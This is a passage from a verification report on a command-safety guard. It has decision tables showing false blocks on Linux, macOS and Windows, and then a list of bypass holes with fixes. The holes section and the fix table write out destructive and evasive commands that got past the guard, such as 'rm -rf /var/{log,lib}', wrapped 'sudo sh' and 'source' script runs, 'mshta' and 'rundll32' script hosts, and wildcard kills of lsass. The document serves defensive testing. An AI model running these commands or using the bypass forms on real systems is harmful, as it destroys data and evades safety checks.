| `pytest` | ALLOW | - | no |
| `python3 -m pytest` | ALLOW | - | no |
| `python3 -m unittest` | ALLOW | - | no |
| `npm test` | ALLOW | - | no |
| `npm install` | ALLOW | - | no |
| `pip install requests` | ALLOW | - | no |
| `python3 -m pip install --upgrade pip` | ALLOW | - | no |
| `apt install curl` | ALLOW | - | no |
| `sudo apt install curl` | ALLOW | - | no |
| `apt update` | ALLOW | - | no |
| `mkdir -p /home/tester/proj/build` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `touch /home/tester/proj/tmp.txt` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `rm /home/tester/proj/tmp.txt` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `rm -rf /home/tester/proj/node_modules` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `echo hi > /home/tester/proj/out.txt` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `cp /home/tester/proj/a.txt /home/tester/proj/b.txt` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `mv /home/tester/proj/a.txt /home/tester/proj/b.txt` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `chmod +x /home/tester/proj/run.sh` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `python3 /home/tester/proj/main.py` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `python3 -m http.server 8000` | ALLOW | - | no |
| `curl -I http://127.0.0.1:8000/` | ALLOW | - | no |
| `tar -czf /home/tester/proj/backup.tgz /home/tester/proj` | WARN | L-50 | **YES (WARN)** — cleared in 110i |
| `kill 12345` | ALLOW | - | no |
| `kill -TERM 12345` | ALLOW | - | no |
| `systemctl status sshd` | ALLOW | - | no |
| `journalctl -n 50` | ALLOW | - | no |

### Macos — 50 commands, 23 false blocks

| Command | Decision | Rule | False block? |
| --- | --- | --- | --- |
| `ls /Users/tester/proj` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `ls -la /Users/tester/proj` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `ls /data/work` | ALLOW | - | no |
| `cat /Users/tester/proj/main.py` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `head -n 20 /Users/tester/proj/main.py` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `tail -n 50 /Users/tester/proj/app.log` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `cat /Users/tester/proj/app.log` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `grep -n def /Users/tester/proj/main.py` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `less /Users/tester/proj/app.log` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `wc -l /Users/tester/proj/main.py` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `stat /Users/tester/proj/main.py` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `du -sh /Users/tester/proj` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `find /Users/tester/proj -name '*.py'` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `cd /Users/tester/proj && git status` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `git status` | ALLOW | - | no |
| `git diff` | ALLOW | - | no |
| `git log --oneline -5` | ALLOW | - | no |
| `git add .` | ALLOW | - | no |
| `git commit -m "fix typo"` | ALLOW | - | no |
| `git clean -n` | ALLOW | - | no |
| `git clean -nd` | ALLOW | - | no |
| `git -C /Users/tester/proj status` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `pytest` | ALLOW | - | no |
| `python3 -m pytest` | ALLOW | - | no |
| `python3 -m unittest` | ALLOW | - | no |
| `npm test` | ALLOW | - | no |
| `npm install` | ALLOW | - | no |
| `pip3 install requests` | ALLOW | - | no |
| `python3 -m pip install --upgrade pip` | ALLOW | - | no |
| `brew install wget` | ALLOW | - | no |
| `brew update` | ALLOW | - | no |
| `brew list` | ALLOW | - | no |
| `pip3 list` | ALLOW | - | no |
| `mkdir -p /Users/tester/proj/build` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `touch /Users/tester/proj/tmp.txt` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `rm /Users/tester/proj/tmp.txt` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `rm -rf /Users/tester/proj/node_modules` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `echo hi > /Users/tester/proj/out.txt` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `cp /Users/tester/proj/a.txt /Users/tester/proj/b.txt` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `mv /Users/tester/proj/a.txt /Users/tester/proj/b.txt` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `chmod +x /Users/tester/proj/run.sh` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `python3 /Users/tester/proj/main.py` | BLOCK | M-19 | **YES (BLOCK-ALL)** — cleared in 110i |
| `python3 -m http.server 8000` | ALLOW | - | no |
| `curl -I http://127.0.0.1:8000/` | ALLOW | - | no |
| `kill 12345` | ALLOW | - | no |
| `kill -TERM 12345` | ALLOW | - | no |
| `defaults read com.apple.finder` | ALLOW | - | no |
| `pmset -g` | ALLOW | - | no |
| `security list-keychains` | ALLOW | - | no |
| `diskutil list` | ALLOW | - | no |

False-block causes:

- **Linux `L-50` (WARN, 24 commands):** all of `/home/**` is only WARN, so every read, write,
  test, commit, log read and delete inside the user's own project stops for confirmation.
- **macOS `M-19` (BLOCK-ALL, 23 commands):** all of `/Users/**` is BLOCK-ALL, including the
  current user's own home. Ordinary work inside `/Users/tester/proj` is refused outright.
- **Windows `SHP-KILL-SYS` (BLOCK-ALL, 2 commands):** `taskkill /pid 4321 /f` and
  `Stop-Process -Id 4321` are blocked even though PID 4321 is the app's own process in
  `app_pids`. The command rule ignores `app_pids` and blocks any forced PID kill.

**Status:** the Windows 2 were cleared in pass 110h (`app_pids` own-process kills allowed); the Linux 24 and macOS 23 were cleared in pass 110i by refining `L-50`, `M-19` and `M-20` while keeping other users' homes, whole-home wipes, sensitive home items and mass deletes inside the home tree blocked. Each `YES` row in Table 4 now carries its pass.

## Holes found in this pass (all closed in pass 110h)

**28 distinct harmful commands get through (4 root causes).** Counts: main fresh round
15 harmful holes of 83 attempts, plus 13 more confirmed in follow-up probes; one more
case-only variant (`taskkill /F /IM lsass*`) makes 29 tested inputs. The by-design
read-only raw-device allow (`type \\.\PhysicalDrive0`) is not counted.

1. **POSIX `rm` brace expansion (Linux, Critical).** `rm -rf /var/{log,lib}` and
   `rm -rf /var/{cache,lib}` pass because `{...}` is not treated as a glob and `/var`
   itself is not a protected prefix. The shell expands this to `/var/log` (`L-61`) and
   `/var/lib` (`L-12`). `rm -rf /{etc,usr}` is only caught by the literal `rm -rf /*`
   pattern; `/var/...` has no root wildcard rule to catch it.
2. **POSIX script execution through wrappers and `source`/`.` (Linux and macOS, High).**
   The script-file check runs only when the immediate head token is a shell or ends in
   `.sh`. Wrapping the shell hides it: `busybox sh /tmp/e.sh`, `env sh /tmp/e.sh`,
   `sudo sh /tmp/e.sh`, `nohup sh /tmp/e.sh` pass on Linux; `env sh /data/evil.sh`,
   `busybox sh /data/evil.sh`, `sudo sh /data/evil.sh` pass on macOS when the script is
   outside protected `/tmp`. So do `. /tmp/x.sh`, `source /tmp/x.sh` (Linux) and
   `source /data/x.sh`, `. /data/x.sh` (Linux) / `source /data/x.sh` (macOS). MacOS only
   blocked the `/tmp` variants because `/tmp` itself is `M-05`.
3. **Windows script hosts and wrapped script execution (High).** The 110e script check
   matches only direct script extensions or `call`. These pass: `wscript C:\Temp\x.vbs`,
   `cscript C:\Temp\x.js`, `mshta C:\Temp\x.hta`, `rundll32 C:\Temp\x.dll,Run`, and
   the wrapped forms `cmd /c wscript C:\Temp\x.vbs` and
   `powershell -Command wscript C:\Temp\x.vbs`.
4. **Windows process kills by wildcard or positional PID (High).** Core-process matching
   does not expand wildcards and only reads `-Name`/`-Im`/`-Id`/`/im`/`/pid`:
   `taskkill /f /im lsass*`, `taskkill /F /IM lsass*`, `Stop-Process -Name lsass*`,
   `Stop-Process 500`, `kill 500`, and `kill -9 lsass` all pass.

Also found, separate from command bypasses:

- **Log redaction leaks (Medium):** 4 of 8 fresh redaction probes keep the secret:
  `Authorization: Basic dXNlcjpwYXNz` (only `Basic` is replaced), same inside a curl
  `-H` header, `mysql -u root -p Secret123` (space after `-p`), and
  `setx API_SECRET abc123` (space-separated assignment).
- **Owner-folder command source label (Low):** when an owner folder rule blocks a
  Windows command (`del C:\Data\SecretFolder\f.txt`), the rule ID is `OWNER-FOLDER-1`
  but `Decision.source` is reported as `default` instead of `owner`.
- **Other-user home tilde (Low):** `rm -rf ~root` is treated as relative to cwd and only
  blocked by the `L-50` WARN, not fail-closed as an other-user home.

**Pass 110h status:** all four root causes (28 distinct commands), the four log-redaction leaks and the owner-source label bug are CLOSED in pass 110h; see `GamePlan/110h-guard-new-holes.md`.

**Pass 110i status:** all 49 false blocks are now CLEARED — Windows 2 in pass 110h, Linux `L-50` 24 and macOS `M-19` 23 in pass 110i; see `GamePlan/110i-guard-false-blocks.md`. The low `rm -rf ~root` other-user-home note (fix item 9) is also CLOSED in pass 110i (fails closed with `DEF-EVASION`).

## Severity-ordered fix list

| # | Severity | Fix | Regression commands |
| --- | --- | --- | --- |
| 1 | Critical | POSIX: expand `{a,b}` brace lists in `_rm_hits` / operand normalisation and apply the same protected-path and root checks to every expansion. | `rm -rf /var/{log,lib}`, `rm -rf /var/{cache,lib}` |
| 2 | High | POSIX: run script-file and pipe-to-shell detection on every form after `_iter_commands` wrapper unwrapping (env/sudo/nohup/busybox), and treat `.`/`source` of a script file as script execution. | `env sh /tmp/e.sh`, `sudo sh /tmp/e.sh`, `busybox sh /data/evil.sh`, `nohup sh /tmp/e.sh`, `. /tmp/x.sh`, `source /tmp/x.sh`, macOS `env sh /data/evil.sh`, `sudo sh /data/evil.sh` |
| 3 | High | Windows: block script hosts `wscript`, `cscript`, `mshta`, `rundll32` (and similar) when given a script/dll target, and apply the script check after `cmd /c` / `powershell -Command` unwrap. | `wscript C:\Temp\x.vbs`, `cscript C:\Temp\x.js`, `mshta C:\Temp\x.hta`, `rundll32 C:\Temp\x.dll,Run`, `cmd /c wscript C:\Temp\x.vbs`, `powershell -Command wscript C:\Temp\x.vbs` |
| 4 | High | Windows: match wildcard image/name patterns against core process names (fail closed on a wildcard that matches a core name), and treat a positional PID for `Stop-Process`/`kill` like `-Id`. | `taskkill /f /im lsass*`, `taskkill /F /IM lsass*`, `Stop-Process -Name lsass*`, `Stop-Process 500`, `kill 500`, `kill -9 lsass` |
| 5 | Medium | Redaction: redact the full value after `Authorization: Basic|Digest|...`, support `-p <value>` with a space, and space-separated `setx`/assignment forms for secret-named variables. | `Authorization: Basic dXNlcjpwYXNz`, `mysql -u root -p Secret123`, `setx API_SECRET abc123` |
| 6 | Medium | macOS/Linux false stops: do not hard-block the current user's own home with `M-19`; scope `M-19` to other users or let own-home paths fall to WARN like `M-20`/`M-21`. On Linux, keep the home WARN only for risky actions, not ordinary reads/tests/commits in the project. | macOS project commands (`ls /Users/tester/proj`, `git -C ...`, `python3 ...`), Linux project commands (24 rows) |
| 7 | Medium | Windows: let `taskkill /pid <app_pid> /f` and `Stop-Process -Id <app_pid>` pass when the PID is in `self.app_pids`; keep blocking other forced PID kills. | `taskkill /pid 4321 /f`, `Stop-Process -Id 4321` with `app_pids=[4321]` |
| 8 | Low | Owner folder command blocks: pass the owner `source` through `check_command` so the decision/log says `owner`. | `del C:\Data\SecretFolder\f.txt` with owner `folders:["SecretFolder"]` |
| 9 | Low | POSIX `_rm_hits`: treat `~otheruser` as an unresolvable other-user home (`DEF-EVASION`) instead of joining it to cwd. | `rm -rf ~root` |

## Not tested

- **No real Linux or macOS host.** POSIX engines ran on Windows with `os_name` passed in.
  The `os.name != "nt"` `realpath` branch, inode/hardlink checks, real `/bin`->`/usr/bin`
  symlink merging, APFS case behaviour and macOS Unicode normalisation were not executed.
- **No destructive command was run.** All decisions came from the guard functions with
  logging disabled. No file, disk, service, registry or process was changed.
- **Synthetic PIDs and owner data.** `app_pids=[4321]` and temporary owner files in a
  temp folder were used; no real running app PID or real owner entry was exercised.
- **Windows `D:` owner folder check** (`D:\Data\Custom\f.txt`) ran on a host with only
  `C:`; the rule is fixed-drive only, so `D:` was not expected to match here.
- **Settings page and HTTP flow** were not opened or clicked; the refusals log API was
  not exercised (out of scope for this code-level pass).
- **Unicode/homoglyph commands and paths**, PowerShell script blocks, `Invoke-Expression`
  beyond the implemented indicators, WMI process creation and other LOLBins were not
  exhaustively tested.
- **Other shells and encodings** (`zsh` extended globs, ANSI-C `$'...'`, brace ranges
  `{1..3}`) were not tested beyond the brace-list cases above.
- **Concurrency, log rotation and refusal-log write failures** were not tested.

Committed locally as MrBubba: `110g: guard verification pass`. Not pushed.

